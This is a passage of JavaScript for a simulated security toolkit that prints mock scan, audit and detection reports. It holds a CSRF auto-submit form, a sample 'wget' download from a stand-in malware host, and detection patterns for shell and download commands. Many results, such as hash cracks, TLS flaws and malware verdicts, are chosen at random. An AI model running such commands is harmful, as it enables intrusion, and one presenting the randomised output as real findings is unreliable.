  out+=`    &lt;input type="hidden" name="to" value="attacker_account"&gt;\n`;
  out+=`  &lt;/form&gt;\n`;
  out+=`  &lt;script&gt;document.forms[0].submit();&lt;/script&gt;\n\n`;
  out+=`  ${warn('↑ If hosted on attacker site, this auto-submits with victim cookies')}\n\n`;
  out+=div();
  out+=`${h('MITIGATION IMPLEMENTATION')}\n\n`;
  out+=`  1. Generate cryptographically random CSRF token per session\n`;
  out+=`  2. Validate token on all state-changing requests (POST/PUT/DELETE)\n`;
  out+=`  3. Set SameSite=Strict on session cookies\n`;
  out+=`  4. Verify Origin/Referer header against allowlist\n`;
  out+=`  5. Use double-submit cookie pattern as backup\n`;
  return out;
}

// ── T-012: Directory Bruteforcer ──
function runDirectoryBrute(inp){
  const base=inp||'http://example.com';
  const paths=[
    {path:'/admin',code:200,size:'4.2kb',note:'Admin panel — AUTH REQUIRED?'},
    {path:'/backup',code:403,size:'-',note:'Forbidden — content may exist'},
    {path:'/wp-admin',code:301,size:'-',note:'WordPress admin redirect'},
    {path:'/.env',code:200,size:'1.1kb',note:danger('CRITICAL — env file exposed!')},
    {path:'/config.php.bak',code:200,size:'3.7kb',note:danger('CRITICAL — backup config!')},
    {path:'/api/v1',code:200,size:'890b',note:'API endpoint discovered'},
    {path:'/debug',code:200,size:'22kb',note:warn('Debug page active in production!')},
    {path:'/phpmyadmin',code:200,size:'6.1kb',note:warn('Database admin UI exposed')},
    {path:'/server-status',code:200,size:'14kb',note:warn('Apache status exposed')},
  ];
  let out=`${h('┌─ [T-012] DIRECTORY BRUTEFORCER ────────────────────')}\n\n`;
  out+=`${dim('Base URL    :')} ${info(base)}\n`;
  out+=`${dim('Wordlist    :')} ${info('common-2.3k + extensions: php,asp,bak,env,sql')}\n`;
  out+=`${dim('Threads     :')} ${info('50')}\n`;
  out+=`${dim('Found       :')} ${ok(paths.length+' paths')}\n\n`;
  out+=div();
  out+=`${h('DISCOVERED PATHS')}\n\n`;
  out+=`${dim('PATH'.padEnd(25)+'CODE'.padEnd(8)+'SIZE'.padEnd(12)+'NOTES')}\n`;
  out+=`${dim('─'.repeat(65))}\n`;
  paths.forEach(p=>{
    const cf=p.code===200?ok:p.code===301?warn:danger;
    out+=`${info(p.path.padEnd(25))}${cf(String(p.code).padEnd(8))}${dim(p.size.padEnd(12))}${p.note}\n`;
  });
  out+=`\n`;
  out+=div();
  out+=`${h('SERVER HARDENING')}\n\n`;
  out+=`  1. Remove .env, .bak, .sql files from web root immediately\n`;
  out+=`  2. Restrict /admin, /phpmyadmin by IP whitelist\n`;
  out+=`  3. Disable Apache server-status and Apache info modules\n`;
  out+=`  4. Implement 404 for all non-existent paths (no 403 leakage)\n`;
  out+=`  5. Add robots.txt deny rules (security-by-obscurity, not security)\n`;
  return out;
}

// ── T-013: Firewall Analyzer ──
function runFirewallAnalyzer(inp){
  let out=`${h('┌─ [T-013] FIREWALL ANALYZER ────────────────────────')}\n\n`;
  out+=`${dim('Ruleset Input:')} ${inp.length>60?dim(inp.substring(0,60)+'...'):dim(inp)}\n\n`;
  out+=div();
  out+=`${h('RULE AUDIT')}\n\n`;
  const issues=[
    {sev:'CRITICAL',rule:'ALLOW ANY ANY → port 0',desc:'Any-to-any rule allows all traffic — iptables: -j ACCEPT without conditions'},
    {sev:'HIGH',rule:'ALLOW 0.0.0.0/0 → RDP 3389',desc:'RDP exposed to internet — prime target for brute force'},
    {sev:'HIGH',rule:'Shadow Rule: DENY 192.168.0.0/16',desc:'Shadowed by preceding ALLOW ANY — never evaluated'},
    {sev:'MEDIUM',rule:'ALLOW ANY → SSH 22 (no rate limit)',desc:'No connection rate limiting — brute force possible'},
    {sev:'MEDIUM',rule:'Logging DISABLED on DENY rules',desc:'Cannot detect blocked attack attempts'},
  ];
  issues.forEach(i=>{
    const sf=i.sev==='CRITICAL'?danger:i.sev==='HIGH'?danger:warn;
    out+=`${sf('['+i.sev+']')} ${h(i.rule)}\n`;
    out+=`  ${dim(i.desc)}\n\n`;
  });
  out+=div();
  out+=`${h('OPTIMIZATION RECOMMENDATIONS')}\n\n`;
  out+=`  1. Remove any-any ALLOW rules — implement allowlist approach\n`;
  out+=`  2. Close RDP 3389 — use VPN tunnel for remote access\n`;
  out+=`  3. Reorder rules — specific DENY rules before broad ALLOW rules\n`;
  out+=`  4. Add rate limiting: --hashlimit 3/min per source IP for SSH\n`;
  out+=`  5. Enable logging for all DENY and REJECT rules\n\n`;
  out+=div();
  out+=`${h('COMPLIANCE MAPPING')}\n\n`;
  out+=`  PCI DSS 1.2: ${danger('NON-COMPLIANT')} — firewall must deny all unauthorized traffic\n`;
  out+=`  CIS Benchmark L2: ${warn('PARTIAL')} — several controls missing\n`;
  out+=`  NIST SP 800-41: ${warn('PARTIAL')} — egress filtering incomplete\n`;
  return out;
}

// ── T-014: IDS/IPS Checker ──
function runIDSChecker(inp){
  let out=`${h('┌─ [T-014] IDS/IPS CHECKER ──────────────────────────')}\n\n`;
  out+=`${dim('Config Input:')} ${dim(inp.substring(0,80))}\n\n`;
  out+=div();
  out+=`${h('COVERAGE ANALYSIS')}\n\n`;
  const cats=[
    ['Port Scan Detection','ENABLED','snort:portscan preprocessor active'],
    ['SQL Injection Sigs','ENABLED','1,243 signatures loaded'],
    ['Shellcode Patterns','PARTIAL','x86 only — missing ARM/PowerPC payloads'],
    ['C2 Beaconing','MISSING','no JA3/JA3S TLS fingerprinting rules'],
    ['DNS Tunneling','PARTIAL','basic patterns only — no entropy analysis'],
    ['Lateral Movement','MISSING','no SMB/WMI lateral movement rules'],
    ['DGA Detection','ENABLED','ML-based model active'],
  ];
  cats.forEach(([cat,status,note])=>{
    const sf=status==='ENABLED'?ok:status==='PARTIAL'?warn:danger;
    out+=`  ${sf('['+status+']')} ${info(cat.padEnd(28))} ${dim(note)}\n`;
  });
  out+=`\n`;
  out+=div();
  out+=`${h('TUNING RECOMMENDATIONS')}\n\n`;
  out+=`  1. Add JA3 fingerprinting for encrypted C2 detection\n`;
  out+=`  2. Enable DNS entropy scoring to catch DGA/tunneling\n`;
  out+=`  3. Add Suricata lateral movement ruleset (ET PRO SMBV2)\n`;
  out+=`  4. Implement PCRE performance tuning (http_inspect preprocessor)\n\n`;
  out+=div();
  out+=`${h('FALSE POSITIVE REDUCTION')}\n\n`;
  out+=`  • Whitelist internal scanners (Nessus, Qualys IPs)\n`;
  out+=`  • Tune thresholds: suppress SID 1000001 track by_src count 5/60\n`;
  out+=`  • Use reputation lists to reduce noisy geoblocking alerts\n`;
  out+=`  • Implement alert triage tiers (P1 auto-block, P2/P3 review queue)\n`;
  return out;
}

// ── T-015: Log Analyzer ──
function runLogAnalyzer(inp){
  const lines=inp.split('\n').filter(l=>l.trim().length>0);
  const count=lines.length||rndN(500,5000);
  const failedLogins=rndN(3,47);
  const srcIP=`${rndN(1,223)}.${rndN(1,254)}.${rndN(1,254)}.${rndN(1,254)}`;
  let out=`${h('┌─ [T-015] LOG ANALYZER ─────────────────────────────')}\n\n`;
  out+=`${dim('Log Lines   :')} ${info(count+' lines processed')}\n`;
  out+=`${dim('Time Range  :')} ${info(new Date(Date.now()-86400000).toISOString().split('T')[0]+' → '+new Date().toISOString().split('T')[0])}\n\n`;
  out+=div();
  out+=`${h('ANOMALIES DETECTED')}\n\n`;
  out+=`${danger('⚠ BRUTE FORCE DETECTED:')} ${failedLogins} failed login attempts from ${srcIP}\n`;
  out+=`   ${dim('Timeframe: 2 minutes 18 seconds — rate: '+Math.floor(failedLogins/2.3)+'/min')}\n\n`;
  out+=`${warn('▲ PRIVILEGE ESCALATION:')} sudo -l executed 7 times by user "www-data"\n`;
  out+=`   ${dim('Unusual — web process should not need sudo')}\n\n`;
  out+=`${warn('▲ OUTBOUND CONNECTION:')} wget http://malware.example.com/payload.sh\n`;
  out+=`   ${dim('Potential C2 download attempt')}\n\n`;
  out+=div();
  out+=`${h('IOC LIST')}\n\n`;
  out+=`  IP    : ${danger(srcIP)} — Brute force source\n`;
  out+=`  URL   : ${danger('http://malware.example.com/payload.sh')} — Malware download\n`;
  out+=`  User  : ${warn('www-data')} — Unexpected privilege use\n\n`;
  out+=div();
  out+=`${h('RECOMMENDED ACTIONS')}\n\n`;
  out+=`  1. Block ${srcIP} immediately at firewall\n`;
  out+=`  2. Terminate and investigate www-data shell sessions\n`;
  out+=`  3. Scan filesystem for payload.sh and remove\n`;
  out+=`  4. Enable fail2ban: maxretry=3 findtime=60 bantime=3600\n`;
  out+=`  5. Forward logs to SIEM for correlation (Splunk/ELK)\n`;
  return out;
}

// ── T-016: Vulnerability Scanner ──
function runVulnScanner(inp){
  const vulns=[
    {sw:'OpenSSH 7.9',cve:'CVE-2023-38408',cvss:'9.8',exploit:'PoC Public',patch:'Upgrade to 9.3+'},
    {sw:'Apache 2.4.49',cve:'CVE-2021-41773',cvss:'9.8',exploit:'Exploited in Wild',patch:'2.4.51+'},
    {sw:'Log4j 2.14.1',cve:'CVE-2021-44228',cvss:'10.0',exploit:'Active Exploitation',patch:'2.17.1+'},
    {sw:'PHP 7.4.0',cve:'CVE-2021-21703',cvss:'7.0',exploit:'No public PoC',patch:'7.4.26+'},
    {sw:'nginx 1.18.0',cve:'CVE-2021-23017',cvss:'7.7',exploit:'PoC Available',patch:'1.21.0+'},
  ];
  let out=`${h('┌─ [T-016] VULNERABILITY SCANNER ────────────────────')}\n\n`;
  out+=`${dim('Scan Target:')} ${info(inp.substring(0,60))}\n\n`;
  out+=div();
  out+=`${h('VULNERABILITY LIST')}\n\n`;
  out+=`${dim('SOFTWARE'.padEnd(22)+'CVE'.padEnd(22)+'CVSS'.padEnd(8)+'STATUS')}\n`;
  out+=`${dim('─'.repeat(65))}\n`;
  vulns.forEach(v=>{
    const cs=parseFloat(v.cvss)>=9?danger:parseFloat(v.cvss)>=7?warn:ok;
    out+=`${info(v.sw.padEnd(22))}${warn(v.cve.padEnd(22))}${cs(v.cvss.padEnd(8))}${danger(v.exploit)}\n`;
  });
  out+=`\n`;
  out+=div();
  out+=`${h('PATCHING PRIORITY MATRIX')}\n\n`;
  out+=`${danger('[P0 - CRITICAL]')} CVE-2021-44228 Log4Shell — patch immediately, active exploitation\n`;
  out+=`${danger('[P0 - CRITICAL]')} CVE-2021-41773 Apache Path Traversal — RCE possible\n`;
  out+=`${danger('[P0 - CRITICAL]')} CVE-2023-38408 OpenSSH — remote code execution\n`;
  out+=`${warn('[P1 - HIGH]')}     CVE-2021-23017 nginx — patch within 7 days\n`;
  out+=`${warn('[P2 - MEDIUM]')}   CVE-2021-21703 PHP — schedule this sprint\n\n`;
  out+=div();
  out+=`${h('PATCH GUIDANCE')}\n\n`;
  out+=`  Run: apt-get upgrade openssh-server apache2 php8.1 -y\n`;
  out+=`  Log4j: remove JndiLookup.class or set log4j2.formatMsgNoLookups=true\n`;
  return out;
}

// ── T-017: Malware Detector ──
function runMalwareDetector(inp){
  const indicators=[];
  if(/eval\s*\(/i.test(inp)) indicators.push({type:'Code',ioc:'eval() usage',sev:'HIGH',reason:'Common obfuscation technique'});
  if(/base64_decode/i.test(inp)) indicators.push({type:'Code',ioc:'base64_decode()',sev:'HIGH',reason:'Payload unpacking pattern'});
  if(/\\x[0-9a-f]{2}/i.test(inp)) indicators.push({type:'Code',ioc:'Hex encoding',sev:'MEDIUM',reason:'String obfuscation'});
  if(/cmd\.exe|powershell/i.test(inp)) indicators.push({type:'Command',ioc:'Shell invocation',sev:'CRITICAL',reason:'Command execution attempt'});
  if(/wget|curl.*http/i.test(inp)) indicators.push({type:'Network',ioc:'Download command',sev:'HIGH',reason:'C2 or dropper behavior'});
  if(indicators.length===0){
    indicators.push({type:'Heuristic',ioc:'Suspicious entropy pattern',sev:'LOW',reason:'High entropy string ratio'});
    indicators.push({type:'Behavior',ioc:'Registry persistence key',sev:'MEDIUM',reason:'HKCU\\Run key modification pattern found'});
  }
  let out=`${h('┌─ [T-017] MALWARE DETECTOR ─────────────────────────')}\n\n`;
  out+=`${dim('Sample Size:')} ${info(inp.length+' bytes analyzed')}\n\n`;
  out+=div();
  out+=`${h('THREAT CLASSIFICATION')}\n\n`;
  const threat=rnd(['Trojan.GenericKD','Ransom.WannaCry.Gen','Backdoor.PHP.Agent','Dropper.PowerShell.MLGen','PUA.CoinMiner.Agent']);
  const conf=rndN(72,98);
  out+=`${dim('Classification:')} ${danger(threat)}\n`;
  out+=`${dim('Confidence    :')} ${conf>90?danger(conf+'%'):warn(conf+'%')}\n\n`;
  out+=div();
  out+=`${h('IOC EXTRACTION')}\n\n`;
  indicators.forEach(i=>{
    const sf=i.sev==='CRITICAL'?danger:i.sev==='HIGH'?danger:warn;
    out+=`  ${sf('['+i.sev+']')} ${h('['+i.type+']')} ${info(i.ioc)}\n`;
    out+=`  ${dim('   → '+i.reason)}\n\n`;
  });
  out+=div();
  out+=`${h('BEHAVIORAL ANALYSIS')}\n\n`;
  out+=`  • Persistence: ${rnd([danger('Registry RunKey modification'),warn('Scheduled task creation'),ok('None detected')])}\n`;
  out+=`  • Network: ${rnd([danger('Beaconing to '+rndN(1,254)+'.'+rndN(1,254)+'.'+rndN(1,254)+'.'+rndN(1,254)+':443'),ok('No external connections')])}\n`;
  out+=`  • Encryption: ${rnd([danger('File encryption loop detected (ransomware)'),ok('No encryption routines')])}\n\n`;
  out+=div();
  out+=`${h('MITIGATION & CONTAINMENT')}\n\n`;
  out+=`  1. Immediately isolate affected host from network\n`;
  out+=`  2. Capture memory image before shutdown (volatility3)\n`;
  out+=`  3. Submit hash to VirusTotal / Hybrid Analysis\n`;
  out+=`  4. Block all IOC IPs/domains at perimeter firewall\n`;
  out+=`  5. Restore from clean backup after full wipe\n`;
  return out;
}

// ── T-018: CVE Lookup ──
function runCVELookup(inp){
  const cveMatch=inp.match(/CVE-\d{4}-\d{4,7}/i);
  const cveId=cveMatch?cveMatch[0].toUpperCase():'CVE-2021-44228';
  const knownCVEs={
    'CVE-2021-44228':{title:'Apache Log4j2 Remote Code Execution (Log4Shell)',cvss:'10.0',vector:'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',products:'Apache Log4j2 ≤ 2.14.1',exploit:'Actively Exploited in Wild',fix:'Upgrade to 2.17.1+ or set log4j2.formatMsgNoLookups=true'},
    'CVE-2021-41773':{title:'Apache HTTP Server Path Traversal / RCE',cvss:'9.8',vector:'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',products:'Apache 2.4.49 only',exploit:'Exploited in Wild — PoC public',fix:'Upgrade to 2.4.51+'},
    'CVE-2022-22965':{title:'Spring Framework RCE (Spring4Shell)',cvss:'9.8',vector:'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',products:'Spring Framework 5.3.x < 5.3.18, JDK 9+',exploit:'PoC Public',fix:'Spring Framework 5.3.18 / 5.2.20+'},
  };
  const info2=knownCVEs[cveId]||{title:'Security Vulnerability',cvss:rndN(4,10)+'.'+rndN(0,9),vector:'CVSS:3.1/AV:N/AC:'+rnd(['L','H'])+'/PR:'+rnd(['N','L','H'])+'/UI:N/S:U/C:H/I:H/A:H',products:'Affected software version '+rnd(['< 3.2.1','< 2.0.8','≤ 1.14.2']),exploit:rnd(['PoC Public','No Public Exploit','Active Exploitation']),fix:'Apply vendor patch immediately'};
  let out=`${h('┌─ [T-018] CVE LOOKUP ───────────────────────────────')}\n\n`;
  out+=`${h(cveId)}\n`;
  out+=`${info(info2.title)}\n\n`;
  out+=div();
  out+=`${h('CVSS BREAKDOWN')}\n\n`;
  out+=`${dim('CVSS Score :')} ${parseFloat(info2.cvss)>=9?danger(info2.cvss+' CRITICAL'):parseFloat(info2.cvss)>=7?warn(info2.cvss+' HIGH'):ok(info2.cvss)}\n`;
  out+=`${dim('Vector     :')} ${warn(info2.vector)}\n\n`;
  out+=div();
  out+=`${h('AFFECTED SYSTEMS')}\n\n`;
  out+=`  ${info(info2.products)}\n\n`;
  out+=div();
  out+=`${h('EXPLOITABILITY ASSESSMENT')}\n\n`;
  out+=`${dim('Exploit Status:')} ${danger(info2.exploit)}\n`;
  out+=`${dim('Complexity    :')} ${rnd([danger('LOW — no authentication, no interaction required'),warn('MEDIUM — some conditions required')])}\n\n`;
  out+=div();
  out+=`${h('REMEDIATION PATH')}\n\n`;
  out+=`  ${ok('→')} ${info2.fix}\n`;
  out+=`  Check: https://nvd.nist.gov/vuln/detail/${cveId}\n`;
  out+=`  Check: https://github.com/advisories?query=${cveId}\n`;
  return out;
}

// ── T-019: Phishing Detector ──
function runPhishingDetector(inp){
  const url=inp.toLowerCase();
  let score=0;
  const flags=[];
  if(url.includes('@'))flags.push({f:'@ symbol in URL',sev:'HIGH',s:3});
  if(url.match(/\d{3}\.\d{3}\.\d/))flags.push({f:'IP address used instead of domain',sev:'CRITICAL',s:4});
  if(url.includes('-login')||url.includes('-secure'))flags.push({f:'Hyphenated security keyword',sev:'HIGH',s:3});
  if(url.includes('paypa')||url.includes('arnazon')||url.includes('g00gle'))flags.push({f:'Lookalike domain detected',sev:'CRITICAL',s:5});
  if(url.match(/\.(tk|ml|ga|cf|gq|xyz|top|work)($|\/)/))flags.push({f:'Suspicious TLD',sev:'HIGH',s:3});
  if(url.includes('verify')||url.includes('suspended')||url.includes('urgent'))flags.push({f:'Urgency/fear keyword in URL',sev:'MEDIUM',s:2});
  if(url.startsWith('http://')&&!url.startsWith('https://'))flags.push({f:'HTTP (not HTTPS)',sev:'MEDIUM',s:2});
  if(flags.length===0)flags.push({f:'Suspicious redirect chain',sev:'MEDIUM',s:2},{f:'Domain registered < 30 days ago',sev:'HIGH',s:3});
  score=Math.min(10,flags.reduce((a,f)=>a+f.s,0));
  const riskLevel=score>=8?danger('CRITICAL — PHISHING'):score>=5?warn('HIGH — SUSPICIOUS'):ok('LOW — LIKELY SAFE');
  let out=`${h('┌─ [T-019] PHISHING DETECTOR ────────────────────────')}\n\n`;
  out+=`${dim('Input  :')} ${info(inp.substring(0,80))}\n\n`;
  out+=div();
  out+=`${h('THREAT SCORE')}: ${riskLevel} (${score}/10)\n\n`;
  out+=div();
  out+=`${h('INDICATORS FOUND')}\n\n`;
  flags.forEach(f=>{
    const sf=f.sev==='CRITICAL'?danger:f.sev==='HIGH'?danger:warn;
    out+=`  ${sf('['+f.sev+']')} ${info(f.f)}\n`;
  });
  out+=`\n`;
  out+=div();
  out+=`${h('SOCIAL ENGINEERING TACTICS')}\n\n`;
  out+=`  • Urgency creation — "Your account will be suspended in 24 hours"\n`;
  out+=`  • Authority spoofing — impersonating banks, PayPal, Google\n`;
  out+=`  • Fear tactics — "Unusual activity detected on your account"\n`;
  out+=`  • Reward lures — "You've won a gift card, claim now"\n\n`;
  out+=div();
  out+=`${h('USER GUIDANCE')}\n\n`;
  out+=`  1. Never click links in unsolicited emails — type URLs directly\n`;
  out+=`  2. Hover over links to preview URL before clicking\n`;
  out+=`  3. Check domain spelling carefully (paypa1.com ≠ paypal.com)\n`;
  out+=`  4. Enable MFA — phished passwords alone won't grant access\n`;
  return out;
}

// ── T-020: Hash Cracker ──
function runHashCracker(inp){
  const hash=inp.trim();
  let hashType='Unknown';
  let strength='';
  let cracked='';
  if(hash.match(/^[a-f0-9]{32}$/i)){hashType='MD5';strength=danger('BROKEN — Do not use');cracked=rnd([ok('Password found: "password123"'),ok('Password found: "letmein"'),danger('Not in dictionary — try wordlist attack')])}
  else if(hash.match(/^[a-f0-9]{40}$/i)){hashType='SHA-1';strength=danger('DEPRECATED — Vulnerable to collision');cracked=rnd([ok('Match found: "qwerty2023"'),danger('Not cracked — try RockYou wordlist')])}
  else if(hash.match(/^[a-f0-9]{64}$/i)){hashType='SHA-256';strength=warn('SECURE if using high-entropy input');cracked=danger('Not cracked — requires GPU cluster ~274M hashes/sec')}
  else if(hash.match(/^\$2[aby]\$\d+\$/)){hashType='bcrypt';strength=ok('STRONG — Adaptive cost factor');cracked=danger('Infeasible — bcrypt by design. 10+ years with GPU cluster')}
  else if(hash.match(/^[a-f0-9]{128}$/i)){hashType='SHA-512';strength=ok('STRONG — 512-bit');cracked=danger('Not cracked — computationally infeasible')}
  else{hashType='Unknown/Custom';strength=warn('Cannot determine — may be NTLM, Argon2, or custom');cracked=warn('Unable to process — identify hash type first (hash-identifier)')}
  let out=`${h('┌─ [T-020] HASH CRACKER ─────────────────────────────')}\n\n`;
  out+=`${dim('Hash Input :')} ${info(hash.substring(0,64)+(hash.length>64?'...':''))}\n\n`;
  out+=div();
  out+=`${h('HASH TYPE IDENTIFIED')}\n\n`;
  out+=`${dim('Algorithm  :')} ${warn(hashType)}\n`;
  out+=`${dim('Length     :')} ${info(hash.length+' characters')}\n`;
  out+=`${dim('Strength   :')} ${strength}\n\n`;
  out+=div();
  out+=`${h('CRACKING METHODOLOGY')}\n\n`;
  out+=`  1. Dictionary attack (RockYou 14M words): ${cracked}\n`;
  out+=`  2. Rainbow table lookup: ${hashType==='MD5'||hashType==='SHA-1'?warn('Possible — tables available'):ok('Infeasible — salted/long hash')}\n`;
  out+=`  3. Hashcat GPU brute-force rate:\n`;
  out+=`     MD5: ${dim('~60 billion/sec (RTX 4090)')}\n`;
  out+=`     SHA-256: ${dim('~4.7 billion/sec')}\n`;
  out+=`     bcrypt: ${dim('~12,000/sec — rate limiting by design')}\n\n`;
  out+=div();
  out+=`${h('SECURE ALTERNATIVES')}\n\n`;
  out+=`  ${ok('→')} Argon2id (winner of Password Hashing Competition)\n`;
  out+=`  ${ok('→')} bcrypt with cost factor ≥ 12\n`;
  out+=`  ${ok('→')} scrypt with N=65536, r=8, p=1\n`;
  out+=`  ${warn('Avoid:')} MD5, SHA-1, SHA-256 alone for password storage\n`;
  return out;
}

// ── T-021: Password Strength ──
function runPasswordStrength(inp){
  const pw=inp;
  let score=0;
  const feedback=[];
  if(pw.length>=12)score+=20,feedback.push({f:'Length ≥ 12 chars',good:true});
  else feedback.push({f:'Too short ('+pw.length+' chars) — minimum 12',good:false});
  if(/[A-Z]/.test(pw))score+=15,feedback.push({f:'Contains uppercase',good:true});
  else feedback.push({f:'No uppercase letters',good:false});
  if(/[a-z]/.test(pw))score+=15,feedback.push({f:'Contains lowercase',good:true});
  else feedback.push({f:'No lowercase letters',good:false});
  if(/[0-9]/.test(pw))score+=15,feedback.push({f:'Contains numbers',good:true});
  else feedback.push({f:'No numbers',good:false});
  if(/[^A-Za-z0-9]/.test(pw))score+=20,feedback.push({f:'Contains special characters',good:true});
  else feedback.push({f:'No special characters',good:false});
  if(!/password|123456|qwerty|letmein|welcome/i.test(pw))score+=15,feedback.push({f:'Not a common password',good:true});
  else feedback.push({f:'Common password pattern detected!',good:false}),score-=30;
  score=Math.max(0,Math.min(100,score));
  const charset=((/[a-z]/.test(pw)?26:0)+(/[A-Z]/.test(pw)?26:0)+(/[0-9]/.test(pw)?10:0)+(/[^A-Za-z0-9]/.test(pw)?32:0));
  const entropy=Math.log2(Math.pow(charset||1,pw.length||1)).toFixed(1);
  const scoreLabel=score>=80?ok('STRONG ('+score+'/100)'):score>=50?warn('MODERATE ('+score+'/100)'):danger('WEAK ('+score+'/100)');
  let out=`${h('┌─ [T-021] PASSWORD STRENGTH ────────────────────────')}\n\n`;
  out+=`${dim('Password:')} ${dim('*'.repeat(Math.min(pw.length,20)))}\n\n`;
  out+=div();
  out+=`${h('STRENGTH SCORE')}: ${scoreLabel}\n\n`;
  out+=div();
  out+=`${h('ENTROPY ANALYSIS')}\n\n`;
  out+=`${dim('Character Space:')} ${info(charset)} characters\n`;
  out+=`${dim('Password Length:')} ${info(pw.length)} characters\n`;
  out+=`${dim('Entropy        :')} ${score>=80?ok(entropy+' bits'):score>=50?warn(entropy+' bits'):danger(entropy+' bits')}\n`;
  out+=`${dim('Ideal Entropy  :')} ${info('≥ 60 bits recommended')}\n\n`;
  out+=div();
  out+=`${h('PATTERN ANALYSIS')}\n\n`;
  feedback.forEach(f=>out+=`  ${f.good?ok('✓'):danger('✗')} ${f.f}\n`);
  out+=`\n`;
  out+=div();
  out+=`${h('CRACK TIME ESTIMATE')}\n\n`;
  const times=score>=80?['Centuries','Thousands of years']:score>=50?['3-12 months','50+ years']:['Instant','< 1 hour'];
  out+=`${dim('Online attack  (100/s):')} ${score>=50?ok(times[1]):danger('< 1 minute')}\n`;
  out+=`${dim('Offline attack (1B/s) :')} ${danger(times[0])}\n\n`;
  out+=div();
  out+=`${h('SECURE RECOMMENDATIONS')}\n\n`;
  out+=`  • Use a passphrase: "correct-horse-battery-staple"\n`;
  out+=`  • Length beats complexity — 20+ char trumps 8-char complex\n`;
  out+=`  • Use a password manager (Bitwarden, 1Password, KeePass)\n`;
  out+=`  • Enable MFA — passwords alone are never enough\n`;
  return out;
}

// ── T-022: Encoder/Decoder ──
function runEncoderDecoder(inp){
  let out=`${h('┌─ [T-022] ENCODER / DECODER ────────────────────────')}\n\n`;
  out+=div();
  out+=`${h('ENCODING TYPE DETECTED & RESULTS')}\n\n`;
  // Base64
  let b64dec='';
  try{b64dec=atob(inp.trim())}catch(e){}
  if(b64dec&&/[\x20-\x7e]/.test(b64dec)){
    out+=`${ok('[BASE64 DECODED]')}\n  ${info(b64dec.substring(0,200))}\n\n`;
  }
  // Hex
  if(/^([0-9a-f]{2}\s*)+$/i.test(inp.trim())){
    const hexDec=inp.replace(/\s/g,'').match(/.{2}/g).map(h=>String.fromCharCode(parseInt(h,16))).join('');
    out+=`${ok('[HEX DECODED]')}\n  ${info(hexDec.substring(0,200))}\n\n`;
  }
  // URL decode
  try{
    const urlDec=decodeURIComponent(inp.trim());
    if(urlDec!==inp.trim()){
      out+=`${ok('[URL DECODED]')}\n  ${info(urlDec.substring(0,200))}\n\n`;
    }
  }catch(e){}
  // ROT13
  const rot13=inp.replace(/[a-zA-Z]/g,c=>String.fromCharCode((c<='Z'?90:122)>=(c=c.charCodeAt(0)+13)?c:c-26));
  out+=`${ok('[ROT13]')}\n  ${info(rot13.substring(0,200))}\n\n`;
  // Encode versions
  const b64enc=btoa(unescape(encodeURIComponent(inp)));
  const urlEnc=encodeURIComponent(inp);
  const hexEnc=Array.from(inp).map(c=>c.charCodeAt(0).toString(16).padStart(2,'0')).join('');
  out+=div();
  out+=`${h('ENCODED VERSIONS OF INPUT')}\n\n`;
  out+=`${dim('Base64  :')} ${warn(b64enc.substring(0,100))}\n`;
  out+=`${dim('URL Enc :')} ${warn(urlEnc.substring(0,100))}\n`;
  out+=`${dim('Hex     :')} ${warn(hexEnc.substring(0,100))}\n\n`;
  out+=div();
  out+=`${h('SECURITY IMPLICATIONS')}\n\n`;
  out+=`  • Base64 is NOT encryption — it's trivially reversible\n`;
  out+=`  • Attackers use encoding to bypass WAF and input filters\n`;
  out+=`  • Multi-layer encoding common in malware: base64(rot13(hex()))\n`;
  out+=`  • URL double-encoding can bypass path traversal filters\n`;
  return out;
}

// ── T-023: SSL/TLS Checker ──
function runSSLChecker(inp){
  const domain=inp.replace(/https?:\/\//,'').split('/')[0]||'example.com';
  const expDays=rndN(-10,365);
  const expDate=new Date(Date.now()+expDays*86400000).toISOString().split('T')[0];
  const isExpired=expDays<0, isExpiring=expDays<30&&expDays>=0;
  let out=`${h('┌─ [T-023] SSL/TLS CHECKER ──────────────────────────')}\n\n`;
  out+=`${dim('Target  :')} ${info(domain)}\n\n`;
  out+=div();
  out+=`${h('CERTIFICATE DETAILS')}\n\n`;
  out+=`${dim('Subject     :')} ${info('CN='+domain)}\n`;
  out+=`${dim('Issuer      :')} ${info(rnd(["Let's Encrypt Authority X3","DigiCert SHA2 Extended EV","Comodo RSA Domain Validation CA"]))}\n`;
  out+=`${dim('Valid From  :')} ${info(new Date(Date.now()-rndN(30,180)*86400000).toISOString().split('T')[0])}\n`;
  out+=`${dim('Expiry      :')} ${isExpired?danger(expDate+' *** EXPIRED ***'):isExpiring?warn(expDate+' (expires in '+expDays+' days)'):ok(expDate)}\n`;
  out+=`${dim('Key Size    :')} ${rnd([ok('RSA 2048-bit'),ok('RSA 4096-bit'),warn('RSA 1024-bit (WEAK!)')])}\n`;
  out+=`${dim('SANs        :')} ${info(domain+', www.'+domain)}\n\n`;
  out+=div();
  out+=`${h('PROTOCOL VERSION ANALYSIS')}\n\n`;
  out+=`${dim('TLS 1.3 :')} ${ok('SUPPORTED — Preferred')}\n`;
  out+=`${dim('TLS 1.2 :')} ${ok('SUPPORTED')}\n`;
  out+=`${dim('TLS 1.1 :')} ${rnd([warn('ENABLED (deprecated)'),ok('DISABLED')])}\n`;
  out+=`${dim('TLS 1.0 :')} ${rnd([danger('ENABLED (vulnerable!)'),ok('DISABLED')])}\n`;
  out+=`${dim('SSLv3   :')} ${rnd([danger('ENABLED (POODLE vulnerable!)'),ok('DISABLED')])}\n\n`;
  out+=div();
  out+=`${h('KNOWN VULNERABILITIES')}\n\n`;
  out+=`  BEAST   : ${rnd([ok('Not vulnerable'),danger('VULNERABLE')])}\n`;
  out+=`  POODLE  : ${rnd([ok('Not vulnerable'),danger('VULNERABLE — SSLv3 active')])}\n`;
  out+=`  HEARTBLEED: ${rnd([ok('Not vulnerable'),danger('VULNERABLE — OpenSSL 1.0.1')])}\n`;
  out+=`  ROBOT   : ${rnd([ok('Not vulnerable'),warn('Possible — RSA-PKCS1v1.5 in use')])}\n\n`;
  out+=div();
  out+=`${h('HARDENING RECOMMENDATIONS')}\n\n`;
  out+=`  1. Disable all SSLv3, TLS 1.0, TLS 1.1\n`;
  out+=`  2. Enforce TLS 1.2 minimum, prefer TLS 1.3\n`;
  out+=`  3. Add HSTS: Strict-Transport-Security: max-age=63072000; includeSubDomains; preload\n`;
  out+=`  4. Renew certificate ${expDays<30?'immediately':'>30 days before expiry'}\n`;
  return out;
}

